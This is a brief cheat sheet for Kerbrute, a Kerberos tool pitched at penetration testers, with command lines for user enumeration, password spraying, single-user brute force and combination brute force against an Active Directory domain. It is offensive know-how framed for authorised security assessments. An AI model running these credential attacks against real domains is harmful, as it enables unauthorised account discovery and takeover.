**Overview:**
- Kerbrute is a open-source security tool developed by ropnop and written in Go. It’s specifically designed to exploit weaknesses in Kerberos pre-authentication within Windows Active Directory environments, making it an essential tool for penetration testers and red team operators.
- Unlike traditional brute-force tools that use SMB or LDAP protocols, Kerbrute communicates directly with the Key Distribution Center (KDC) over port 88. This approach is significantly faster and allows for user enumeration without triggering account lockouts — a critical advantage during security assessments.
---
## User Enumeration

```bash
./kerbrute userenum -d domain.local users.txt
```

Discovers valid usernames by analyzing Kerberos pre-authentication error codes. When a username exists, the KDC returns a different error than for non-existent users.

## Password Spraying

```bash
./kerbrute passwordspray -d domain.local users.txt "Password123"
```

Tests a single password across many accounts while avoiding lockouts.

## Brute Force User

```bash
./kerbrute bruteuser -d domain.local passwords.txt admin
```

Attempts multiple passwords against a single user account.

## Full Brute Force

```bash
./kerbrute bruteforce -d domain.local combos.txt
```

Combines usernames and passwords in a comprehensive attack.